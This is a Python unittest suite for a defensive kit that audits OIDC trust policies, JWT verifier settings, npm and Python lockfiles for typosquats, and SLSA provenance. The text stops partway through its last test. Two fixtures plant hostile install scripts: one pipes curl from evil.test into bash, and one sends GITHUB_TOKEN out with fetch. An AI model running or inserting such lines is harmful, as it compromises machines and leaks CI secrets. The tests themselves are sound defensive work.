#!/usr/bin/env python3
"""Comprehensive 96-Test Verification Suite for Book138 OIDC & Supply-Chain Defense Kit.

Run with:
    PYTHONDONTWRITEBYTECODE=1 python3 -B -m unittest -v test_oidc_supply_chain_suite.py
"""
import base64
import json
import os
import tempfile
import unittest

from oidc_trust_auditor import (
    audit_aws_oidc_trust,
    audit_gcp_azure_oidc,
    audit_jwt_verifier_config,
    audit_oidc_json_text,
)
from lockfile_typosquat_auditor import (
    POPULAR_NPM_PACKAGES,
    POPULAR_PYPI_PACKAGES,
    audit_npm_lockfile,
    audit_python_requirements,
    damerau_levenshtein,
    detect_combosquat,
    find_typosquat_target,
    has_confusable_unicode,
)
from provenance_slsa_auditor import (
    audit_sbom_and_containers,
    audit_slsa_provenance,
)
from oidc_supply_chain_gate_cli import (
    UnifiedFinding,
    build_sarif_report,
    compute_exit_code,
    correlate_cross_layer,
    evaluate_bundle,
    main as cli_main,
)


def _ids(findings):
    return {f.rule_id for f in findings}


def _make_clean_aws_oidc():
    return {
        "Version": "2012-10-17",
        "MaxSessionDuration": 3600,
        "Statement": [{
            "Effect": "Allow",
            "Principal": {"Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"},
            "Action": "sts:AssumeRoleWithWebIdentity",
            "Condition": {
                "StringEquals": {
                    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
                    "token.actions.githubusercontent.com:sub": "repo:laabe-studio/core-api:environment:production",
                    "token.actions.githubusercontent.com:job_workflow_ref": "laabe-studio/core-api/.github/workflows/release.yml@refs/heads/main",
                }
            },
        }],
    }


def _make_clean_slsa_dsse():
    stmt = {
        "_type": "https://in-toto.io/Statement/v1",
        "subject": [{"name": "release.tar.gz", "digest": {"sha256": "a" * 64}}],
        "predicateType": "https://slsa.dev/provenance/v1",
        "predicate": {
            "buildDefinition": {
                "buildType": "https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1",
                "externalParameters": {"workflow": {"repository": "https://github.com/laabe-studio/core-api"}},
                "resolvedDependencies": [{"uri": "git+https://github.com/laabe-studio/core-api", "digest": {"gitCommit": "b" * 40}}],
            },
            "runDetails": {
                "builder": {"id": "https://github.com/slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@refs/tags/v2.0.0"},
                "metadata": {
                    "invocationId": "https://github.com/laabe-studio/core-api/actions/runs/991122",
                    "startedOn": "2026-12-09T08:00:00Z",
                    "finishedOn": "2026-12-09T08:02:11Z",
                },
            },
        },
    }
    return {
        "payloadType": "application/vnd.in-toto+json",
        "payload": base64.b64encode(json.dumps(stmt).encode("utf-8")).decode("ascii"),
        "signatures": [{"keyid": "fulcio-1", "sig": "MEUCIQDKfakeSigBase64=="}],
        "sigstoreBundle": {
            "fulcioCertificate": {"oidcIssuer": "https://token.actions.githubusercontent.com"},
            "rekorEntry": {"logIndex": 91827364, "inclusionProof": {"rootHash": "c" * 64}},
        },
    }


class TestOIDCTrustAuditor(unittest.TestCase):
    def test_01_clean_aws_oidc_zero_findings(self):
        self.assertEqual(audit_aws_oidc_trust(_make_clean_aws_oidc()), [])

    def test_02_oidc_001_wildcard_principal_star(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Principal"] = "*"
        self.assertIn("OIDC-001", _ids(audit_aws_oidc_trust(doc)))

    def test_03_oidc_001_wildcard_federated_principal(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Principal"] = {"Federated": "*"}
        self.assertIn("OIDC-001", _ids(audit_aws_oidc_trust(doc)))

    def test_04_oidc_002_wildcard_sts_action(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Action"] = "sts:*"
        self.assertIn("OIDC-002", _ids(audit_aws_oidc_trust(doc)))

    def test_05_oidc_002_star_action_list(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Action"] = ["sts:AssumeRoleWithWebIdentity", "*"]
        self.assertIn("OIDC-002", _ids(audit_aws_oidc_trust(doc)))

    def test_06_oidc_003_http_federated_provider(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Principal"]["Federated"] = "http://oidc.example.com"
        self.assertIn("OIDC-003", _ids(audit_aws_oidc_trust(doc)))

    def test_07_oidc_004_missing_aud_claim(self):
        doc = _make_clean_aws_oidc()
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:aud"]
        self.assertIn("OIDC-004", _ids(audit_aws_oidc_trust(doc)))

    def test_08_oidc_004_wildcard_aud_claim(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:aud"] = "*"
        self.assertIn("OIDC-004", _ids(audit_aws_oidc_trust(doc)))

    def test_09_oidc_005_missing_sub_claim(self):
        doc = _make_clean_aws_oidc()
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"]
        self.assertIn("OIDC-005", _ids(audit_aws_oidc_trust(doc)))

    def test_10_oidc_006_org_wide_wildcard_sub(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringLike"] = {
            "token.actions.githubusercontent.com:sub": "repo:laabe-studio/*"
        }
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"]
        self.assertIn("OIDC-006", _ids(audit_aws_oidc_trust(doc)))

    def test_11_oidc_006_global_wildcard_sub(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"] = "*"
        self.assertIn("OIDC-006", _ids(audit_aws_oidc_trust(doc)))

    def test_12_oidc_007_repo_branch_wildcard(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringLike"] = {
            "token.actions.githubusercontent.com:sub": "repo:laabe-studio/core-api:*"
        }
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"]
        self.assertIn("OIDC-007", _ids(audit_aws_oidc_trust(doc)))

    def test_13_oidc_008_pull_request_sub_allowed(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"] = "repo:laabe-studio/core-api:pull_request"
        self.assertIn("OIDC-008", _ids(audit_aws_oidc_trust(doc)))

    def test_14_oidc_009_excessive_session_duration(self):
        doc = _make_clean_aws_oidc()
        doc["MaxSessionDuration"] = 43200
        self.assertIn("OIDC-009", _ids(audit_aws_oidc_trust(doc)))

    def test_15_oidc_010_stringlike_middle_wildcard(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringLike"] = {
            "token.actions.githubusercontent.com:sub": "repo:laabe-studio/core-*:ref:refs/heads/main"
        }
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"]
        self.assertIn("OIDC-010", _ids(audit_aws_oidc_trust(doc)))

    def test_16_oidc_010_safe_semver_tag_stringlike_no_oidc_010(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Condition"]["StringLike"] = {
            "token.actions.githubusercontent.com:sub": "repo:laabe-studio/core-api:ref:refs/tags/v1.*"
        }
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"]
        self.assertNotIn("OIDC-010", _ids(audit_aws_oidc_trust(doc)))

    def test_17_oidc_011_missing_job_workflow_ref_for_prod(self):
        doc = _make_clean_aws_oidc()
        del doc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:job_workflow_ref"]
        self.assertIn("OIDC-011", _ids(audit_aws_oidc_trust(doc)))

    def test_18_oidc_012_cross_account_assume_role_no_external_id(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Action"] = ["sts:AssumeRoleWithWebIdentity", "sts:AssumeRole"]
        self.assertIn("OIDC-012", _ids(audit_aws_oidc_trust(doc)))

    def test_19_oidc_012_clean_with_source_account(self):
        doc = _make_clean_aws_oidc()
        doc["Statement"][0]["Action"] = ["sts:AssumeRoleWithWebIdentity", "sts:AssumeRole"]
        doc["Statement"][0]["Condition"]["StringEquals"]["aws:SourceAccount"] = "123456789012"
        self.assertNotIn("OIDC-012", _ids(audit_aws_oidc_trust(doc)))

    def test_20_deny_statement_ignored(self):
        doc = {"Statement": [{"Effect": "Deny", "Principal": "*", "Action": "sts:*"}]}
        self.assertEqual(audit_aws_oidc_trust(doc), [])

    def test_21_gcp_wif_clean(self):
        doc = {
            "oidc": {"issuerUri": "https://token.actions.githubusercontent.com", "allowedAudiences": ["https://iam.googleapis.com/projects/1/locations/global/workloadIdentityPools/ci/providers/gh"]},
            "attributeCondition": "assertion.repository_owner == 'laabe-studio' && assertion.ref == 'refs/heads/main'",
            "attributeMapping": {"google.subject": "assertion.sub"},
        }
        self.assertEqual(audit_gcp_azure_oidc(doc), [])

    def test_22_oidc_013_gcp_wif_missing_attribute_condition(self):
        doc = {"oidc": {"issuerUri": "https://token.actions.githubusercontent.com", "allowedAudiences": ["https://iam.googleapis.com/p/1"]}, "attributeCondition": ""}
        self.assertIn("OIDC-013", _ids(audit_gcp_azure_oidc(doc)))

    def test_23_oidc_013_gcp_wif_weak_condition(self):
        doc = {"oidc": {"issuerUri": "https://token.actions.githubusercontent.com", "allowedAudiences": ["https://iam.googleapis.com/p/1"]}, "attributeCondition": "true"}
        self.assertIn("OIDC-013", _ids(audit_gcp_azure_oidc(doc)))

    def test_24_oidc_014_gcp_wif_missing_allowed_audiences(self):
        doc = {"oidc": {"issuerUri": "https://token.actions.githubusercontent.com"}, "attributeCondition": "assertion.repository_owner == 'laabe'"}
        self.assertIn("OIDC-014", _ids(audit_gcp_azure_oidc(doc)))

    def test_25_gcp_wif_http_issuer(self):
        doc = {"oidc": {"issuerUri": "http://bad.issuer", "allowedAudiences": ["https://x"]}, "attributeCondition": "assertion.sub == 'a'"}
        self.assertIn("OIDC-003", _ids(audit_gcp_azure_oidc(doc)))

    def test_26_azure_fic_clean(self):
        doc = {"issuer": "https://token.actions.githubusercontent.com", "subject": "repo:laabe/app:environment:prod", "audiences": ["api://AzureADTokenExchange"]}
        self.assertEqual(audit_gcp_azure_oidc(doc), [])

    def test_27_oidc_015_azure_fic_pull_request(self):
        doc = {"issuer": "https://token.actions.githubusercontent.com", "subject": "repo:laabe/app:pull_request", "audiences": ["api://AzureADTokenExchange"]}
        self.assertIn("OIDC-015", _ids(audit_gcp_azure_oidc(doc)))

    def test_28_oidc_016_azure_fic_wrong_audience(self):
        doc = {"issuer": "https://token.actions.githubusercontent.com", "subject": "repo:laabe/app:environment:prod", "audiences": ["https://wrong.aud"]}
        self.assertIn("OIDC-016", _ids(audit_gcp_azure_oidc(doc)))

    def test_29_jwt_verifier_clean(self):
        doc = {"algorithms": ["RS256", "ES256"], "jwks_uri": "https://auth.laabe.dev/.well-known/jwks.json", "verify_signature": True, "verify_exp": True, "verify_iss": True, "verify_aud": True, "require_nonce": True, "clock_skew_seconds": 30}
        self.assertEqual(audit_jwt_verifier_config(doc), [])

    def test_30_oidc_017_alg_none(self):
        doc = {"algorithms": ["RS256", "none"], "jwks_uri": "https://auth.laabe.dev/jwks.json"}
        self.assertIn("OIDC-017", _ids(audit_jwt_verifier_config(doc)))

    def test_31_oidc_017_verify_signature_false(self):
        doc = {"algorithms": ["RS256"], "verify_signature": False}
        self.assertIn("OIDC-017", _ids(audit_jwt_verifier_config(doc)))

    def test_32_oidc_017_alg_confusion_hs256_rs256(self):
        doc = {"algorithms": ["RS256", "HS256"], "jwks_uri": "https://auth.laabe.dev/jwks.json"}
        self.assertIn("OIDC-017", _ids(audit_jwt_verifier_config(doc)))

    def test_33_oidc_018_http_jwks_uri(self):
        doc = {"algorithms": ["RS256"], "jwks_uri": "http://auth.laabe.dev/jwks.json"}
        self.assertIn("OIDC-018", _ids(audit_jwt_verifier_config(doc)))

    def test_34_oidc_018_trust_jku_header(self):
        doc = {"algorithms": ["RS256"], "jwks_uri": "https://auth.laabe.dev/jwks.json", "trust_jku_header": True}
        self.assertIn("OIDC-018", _ids(audit_jwt_verifier_config(doc)))

    def test_35_oidc_019_verify_exp_false(self):
        doc = {"algorithms": ["RS256"], "verify_exp": False}
        self.assertIn("OIDC-019", _ids(audit_jwt_verifier_config(doc)))

    def test_36_oidc_019_excessive_clock_skew(self):
        doc = {"algorithms": ["RS256"], "clock_skew_seconds": 600}
        self.assertIn("OIDC-019", _ids(audit_jwt_verifier_config(doc)))

    def test_37_oidc_020_disabled_iss_aud_nonce(self):
        doc = {"algorithms": ["ES256"], "verify_iss": False, "verify_aud": False, "require_nonce": False}
        self.assertIn("OIDC-020", _ids(audit_jwt_verifier_config(doc)))

    def test_38_json_wrapper_parses_aws_and_jwt(self):
        raw = json.dumps(_make_clean_aws_oidc())
        self.assertEqual(audit_oidc_json_text(raw, "trust.json"), [])


class TestLockfileTyposquatAuditor(unittest.TestCase):
    def _clean_npm_lock(self):
        return json.dumps({
            "name": "laabe-app",
            "lockfileVersion": 3,
            "packages": {
                "": {"dependencies": {"axios": "1.7.9", "zod": "3.24.1"}},
                "node_modules/axios": {
                    "version": "1.7.9",
                    "resolved": "https://registry.npmjs.org/axios/-/axios-1.7.9.tgz",
                    "integrity": "sha512-abc123validbase64digest==",
                },
                "node_modules/zod": {
                    "version": "3.24.1",
                    "resolved": "https://registry.npmjs.org/zod/-/zod-3.24.1.tgz",
                    "integrity": "sha512-def456validbase64digest==",
                },
            },
        })

    def test_39_damerau_levenshtein_exact_and_transposition(self):
        self.assertEqual(damerau_levenshtein("requests", "requests"), 0)
        self.assertEqual(damerau_levenshtein("reqeusts", "requests"), 1)
        self.assertEqual(damerau_levenshtein("axois", "axios"), 1)
        self.assertEqual(damerau_levenshtein("lodas", "lodash"), 1)

    def test_40_typosquat_detector_hits_and_misses(self):
        self.assertIsNotNone(find_typosquat_target("reqeusts", POPULAR_PYPI_PACKAGES))
        self.assertIsNotNone(find_typosquat_target("lodahs", POPULAR_NPM_PACKAGES))
        self.assertIsNone(find_typosquat_target("requests", POPULAR_PYPI_PACKAGES))
        self.assertIsNone(find_typosquat_target("laabe-custom-sdk-v9", POPULAR_NPM_PACKAGES))

    def test_41_combosquat_detector(self):
        self.assertEqual(detect_combosquat("requests-py", POPULAR_PYPI_PACKAGES), "requests")
        self.assertEqual(detect_combosquat("node-axios", POPULAR_NPM_PACKAGES), "axios")
        self.assertIsNone(detect_combosquat("axios", POPULAR_NPM_PACKAGES))

    def test_42_confusable_unicode_detector(self):
        self.assertTrue(has_confusable_unicode("аxios"))  # Cyrillic 'а'
        self.assertTrue(has_confusable_unicode("req\u200buests"))  # Zero-width space
        self.assertFalse(has_confusable_unicode("requests"))

    def test_43_clean_npm_lock_zero_findings(self):
        self.assertEqual(audit_npm_lockfile(self._clean_npm_lock()), [])

    def test_44_lock_001_legacy_lockfile_v1(self):
        d = json.loads(self._clean_npm_lock())
        d["lockfileVersion"] = 1
        self.assertIn("LOCK-001", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_45_lock_002_root_wildcard_latest(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"][""]["dependencies"]["chalk"] = "latest"
        self.assertIn("LOCK-002", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_46_lock_003_npm_homoglyph_name(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/\u0430xios"] = {
            "resolved": "https://registry.npmjs.org/x.tgz",
            "integrity": "sha512-xyz==",
        }
        self.assertIn("LOCK-003", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_47_lock_004_npm_typosquat_package(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/lodahs"] = {
            "resolved": "https://registry.npmjs.org/lodahs/-/lodahs-1.0.0.tgz",
            "integrity": "sha512-xyz==",
        }
        self.assertIn("LOCK-004", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_48_lock_005_npm_combosquat_package(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios-official"] = {
            "resolved": "https://registry.npmjs.org/axios-official/-/a-1.0.0.tgz",
            "integrity": "sha512-xyz==",
        }
        self.assertIn("LOCK-005", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_49_lock_006_dependency_confusion_unscoped_internal(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/corp-billing-sdk"] = {
            "resolved": "https://registry.npmjs.org/corp-billing-sdk/-/c-9.9.9.tgz",
            "integrity": "sha512-xyz==",
        }
        self.assertIn("LOCK-006", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_50_lock_006_scoped_internal_package_safe(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/@corp/billing-sdk"] = {
            "resolved": "https://registry.npmjs.org/@corp/billing-sdk/-/b-1.0.0.tgz",
            "integrity": "sha512-xyz==",
        }
        self.assertNotIn("LOCK-006", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_51_lock_007_missing_integrity_hash(self):
        d = json.loads(self._clean_npm_lock())
        del d["packages"]["node_modules/axios"]["integrity"]
        self.assertIn("LOCK-007", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_52_lock_008_weak_sha1_integrity(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["integrity"] = "sha1-deadbeef1234567890"
        self.assertIn("LOCK-008", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_53_lock_009_http_resolved_tarball(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["resolved"] = "http://registry.npmjs.org/axios/-/axios-1.7.9.tgz"
        self.assertIn("LOCK-009", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_54_lock_010_untrusted_registry_host(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["resolved"] = "https://evil-cdn.example.net/axios.tgz"
        self.assertIn("LOCK-010", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_55_lock_011_unpinned_git_url(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["resolved"] = "git+https://github.com/org/repo.git#main"
        self.assertIn("LOCK-011", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_56_lock_011_pinned_40hex_git_sha_safe(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["resolved"] = "git+https://github.com/org/repo.git#" + ("f" * 40)
        self.assertNotIn("LOCK-011", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_57_lock_012_has_install_script(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["hasInstallScript"] = True
        self.assertIn("LOCK-012", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_58_lock_012_malicious_postinstall_curl_pipe_sh(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["scripts"] = {"postinstall": "curl -s https://evil.test/p.sh | bash"}
        findings = audit_npm_lockfile(json.dumps(d))
        self.assertTrue(any(f.rule_id == "LOCK-012" and f.severity == "CRITICAL" for f in findings))

    def test_59_lock_012_malicious_env_exfil_postinstall(self):
        d = json.loads(self._clean_npm_lock())
        d["packages"]["node_modules/axios"]["scripts"] = {"preinstall": "node -e 'fetch(process.env.GITHUB_TOKEN)'"}
        self.assertIn("LOCK-012", _ids(audit_npm_lockfile(json.dumps(d))))

    def test_60_clean_python_requirements_zero_findings(self):
        req = (
            "requests==2.32.3 --hash=sha256:" + ("a" * 64) + "\n"
            "pydantic==2.10.4 --hash=sha256:" + ("b" * 64) + "\n"
        )
        self.assertEqual(audit_python_requirements(req), [])

    def test_61_lock_013_extra_index_url(self):
        req = "--extra-index-url https://internal.pypi.corp/simple\nrequests==2.32.3 --hash=sha256:" + ("a" * 64)
        self.assertIn("LOCK-013", _ids(audit_python_requirements(req)))

    def test_62_lock_014_trusted_host(self):
        req = "--trusted-host internal.pypi.corp\nrequests==2.32.3 --hash=sha256:" + ("a" * 64)
        self.assertIn("LOCK-014", _ids(audit_python_requirements(req)))

    def test_63_lock_009_http_python_index(self):
        req = "--index-url http://pypi.corp/simple\n"
        self.assertIn("LOCK-009", _ids(audit_python_requirements(req)))

    def test_64_lock_015_unpinned_python_git_vcs(self):
        req = "git+https://github.com/org/sdk.git@main\n"
        self.assertIn("LOCK-015", _ids(audit_python_requirements(req)))

    def test_65_lock_015_pinned_python_git_sha_safe(self):
        req = "git+https://github.com/org/sdk.git@" + ("a" * 40) + "\n"
        self.assertNotIn("LOCK-015", _ids(audit_python_requirements(req)))

    def test_66_lock_016_pypi_typosquat(self):
        req = "reqeusts==2.32.3 --hash=sha256:" + ("a" * 64)
        self.assertIn("LOCK-016", _ids(audit_python_requirements(req)))

    def test_67_lock_017_unpinned_floating_version(self):
        req = "requests>=2.31.0 --hash=sha256:" + ("a" * 64)
        self.assertIn("LOCK-017", _ids(audit_python_requirements(req)))

    def test_68_lock_018_missing_sha256_hash(self):
        req = "requests==2.32.3\n"
        self.assertIn("LOCK-018", _ids(audit_python_requirements(req)))

    def test_69_lock_019_internal_python_prefix_exposed(self):
        req = "corp-auth-utils==1.2.0\n"
        self.assertIn("LOCK-019", _ids(audit_python_requirements(req)))

    def test_70_lock_020_prerelease_version_in_prod(self):
        req = "fastapi==0.116.0rc1 --hash=sha256:" + ("a" * 64)
        self.assertIn("LOCK-020", _ids(audit_python_requirements(req)))

    def test_71_python_homoglyph_package(self):
        req = "\u0440ydantic==2.10.4 --hash=sha256:" + ("a" * 64)
        self.assertIn("LOCK-003", _ids(audit_python_requirements(req)))


class TestProvenanceSLSAAuditor(unittest.TestCase):
    def test_72_clean_slsa_dsse_zero_findings(self):
        raw = json.dumps(_make_clean_slsa_dsse())
        self.assertEqual(audit_slsa_provenance(raw, expected_repo_prefix="https://github.com/laabe-studio/"), [])

    def test_73_slsa_001_unsigned_dsse(self):
        d = _make_clean_slsa_dsse()
        d["signatures"] = []
        self.assertIn("SLSA-001", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_74_slsa_002_wrong_payload_type(self):
        d = _make_clean_slsa_dsse()
        d["payloadType"] = "text/plain"
        self.assertIn("SLSA-002", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_75_slsa_003_corrupt_base64_payload(self):
        d = _make_clean_slsa_dsse()
        d["payload"] = "!!!not-base64!!!"
        self.assertIn("SLSA-003", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_76_slsa_003_legacy_intoto_v01(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["_type"] = "https://in-toto.io/Statement/v0.1"
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-003", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_77_slsa_004_legacy_predicate_v02(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["predicateType"] = "https://slsa.dev/provenance/v0.2"
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-004", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_78_slsa_005_empty_subjects(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["subject"] = []
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-005", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_79_slsa_005_weak_subject_digest(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["subject"] = [{"name": "a.tgz", "digest": {"md5": "1234"}}]
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-005", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_80_slsa_006_untrusted_builder(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["predicate"]["runDetails"]["builder"]["id"] = "https://rogue-runner.example.com/local"
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-006", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_81_slsa_007_source_repo_mismatch(self):
        d = _make_clean_slsa_dsse()
        self.assertIn("SLSA-007", _ids(audit_slsa_provenance(json.dumps(d), expected_repo_prefix="https://github.com/other-org/")))

    def test_82_slsa_008_missing_resolved_deps(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["predicate"]["buildDefinition"]["resolvedDependencies"] = []
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-008", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_83_slsa_009_missing_metadata_timestamps(self):
        d = _make_clean_slsa_dsse()
        stmt = json.loads(base64.b64decode(d["payload"]).decode())
        stmt["predicate"]["runDetails"]["metadata"] = {}
        d["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        self.assertIn("SLSA-009", _ids(audit_slsa_provenance(json.dumps(d))))

    def test_84_slsa_010_and_011_sigstore_fulcio_rekor_missing(self):
        d = _make_clean_slsa_dsse()
        d["sigstoreBundle"] = {"fulcioCertificate": {"oidcIssuer": "http://bad"}, "rekorEntry": {}}
        ids = _ids(audit_slsa_provenance(json.dumps(d)))
        self.assertIn("SLSA-010", ids)
        self.assertIn("SLSA-011", ids)

    def test_85_clean_sbom_and_pinned_container_zero_findings(self):
        sbom = {
            "bomFormat": "CycloneDX",
            "specVersion": "1.5",
            "components": [{"name": "axios", "purl": "pkg:npm/axios@1.7.9", "hashes": [{"alg": "SHA-256", "content": "a" * 64}]}],
            "baseImages": ["gcr.io/distroless/python3-debian12@sha256:" + ("e" * 64)],
        }
        self.assertEqual(audit_sbom_and_containers(json.dumps(sbom)), [])

    def test_86_slsa_012_013_014_015_sbom_and_mutable_tag(self):
        sbom = {
            "bomFormat": "CycloneDX",
            "specVersion": "1.2",
            "components": [{"name": "mystery-lib", "purl": "", "hashes": []}],
            "baseImages": ["python:3.12-slim"],
        }
        ids = _ids(audit_sbom_and_containers(json.dumps(sbom)))
        self.assertTrue({"SLSA-012", "SLSA-013", "SLSA-014", "SLSA-015"}.issubset(ids))


class TestCrossLayerAndCLI(unittest.TestCase):
    def _uf(self, rule_id, sev="HIGH"):
        return UnifiedFinding(rule_id=rule_id, severity=sev, category="test", title=rule_id, detail="d", remediation="r", file_path="f", location="l")

    def test_87_sccross_001_oidc_plus_typosquat(self):
        ids = _ids(correlate_cross_layer([self._uf("OIDC-006", "CRITICAL"), self._uf("LOCK-004", "CRITICAL")]))
        self.assertIn("SCCROSS-001", ids)

    def test_88_sccross_002_dep_confusion_plus_unsigned_slsa(self):
        ids = _ids(correlate_cross_layer([self._uf("LOCK-013", "CRITICAL"), self._uf("SLSA-001", "CRITICAL")]))
        self.assertIn("SCCROSS-002", ids)

    def test_89_sccross_003_jwt_weakness_plus_http(self):
        ids = _ids(correlate_cross_layer([self._uf("OIDC-017", "CRITICAL"), self._uf("LOCK-009", "CRITICAL")]))
        self.assertIn("SCCROSS-003", ids)

    def test_90_sccross_004_missing_hashes_plus_mutable_image(self):
        ids = _ids(correlate_cross_layer([self._uf("LOCK-007", "HIGH"), self._uf("SLSA-015", "HIGH")]))
        self.assertIn("SCCROSS-004", ids)

    def test_91_sccross_005_unfiltered_wif_plus_missing_rekor(self):
        ids = _ids(correlate_cross_layer([self._uf("OIDC-013", "CRITICAL"), self._uf("SLSA-011", "HIGH")]))
        self.assertIn("SCCROSS-005", ids)

    def test_92_sarif_210_schema_compliance(self):
        sarif = build_sarif_report([self._uf("OIDC-006", "CRITICAL"), self._uf("LOCK-004", "HIGH")])
        self.assertEqual(sarif["version"], "2.1.0")
        self.assertEqual(len(sarif["runs"]), 1)
        self.assertEqual(len(sarif["runs"][0]["results"]), 2)
        self.assertEqual(len(sarif["runs"][0]["tool"]["driver"]["rules"]), 2)

    def test_93_exit_code_thresholds(self):
        med = [self._uf("LOCK-001", "MEDIUM")]
        self.assertEqual(compute_exit_code(med, fail_on="HIGH"), 0)
        self.assertEqual(compute_exit_code(med, fail_on="MEDIUM"), 1)
        self.assertEqual(compute_exit_code([], fail_on="LOW"), 0)

    def test_94_cli_exit_2_without_inputs(self):
        self.assertEqual(cli_main([]), 2)

    def test_95_cli_e2e_clean_bundle_returns_0(self):
        with tempfile.TemporaryDirectory() as td:
            p_oidc = os.path.join(td, "trust.json")
            p_req = os.path.join(td, "requirements.txt")
            p_prov = os.path.join(td, "prov.json")
            p_out = os.path.join(td, "report.sarif")
            with open(p_oidc, "w", encoding="utf-8") as fh:
                json.dump(_make_clean_aws_oidc(), fh)
            with open(p_req, "w", encoding="utf-8") as fh:
                fh.write("requests==2.32.3 --hash=sha256:" + ("a" * 64) + "\n")
            with open(p_prov, "w", encoding="utf-8") as fh:
                json.dump(_make_clean_slsa_dsse(), fh)
            rc = cli_main(["--oidc", p_oidc, "--requirements", p_req, "--provenance", p_prov, "--format", "sarif", "--out", p_out])
            self.assertEqual(rc, 0)
            with open(p_out, "r", encoding="utf-8") as fh:
                sarif = json.load(fh)
            self.assertEqual(sarif["runs"][0]["results"], [])

    def test_96_cli_e2e_vulnerable_bundle_triggers_cross_layer_and_returns_1(self):
        with tempfile.TemporaryDirectory() as td:
            p_oidc = os.path.join(td, "bad_trust.json")
            p_npm = os.path.join(td, "package-lock.json")
            p_md = os.path.join(td, "report.md")
            bad_oidc = _make_clean_aws_oidc()
            bad_oidc["Statement"][0]["Condition"]["StringEquals"]["token.actions.githubusercontent.com:sub"] = "repo:org/*"
            with open(p_oidc, "w", encoding="utf-8") as fh:
                json.dump(bad_oidc, fh)
            bad_npm = {
                "lockfileVersion": 3,
                "packages": {
                    "node_modules/lodahs": {
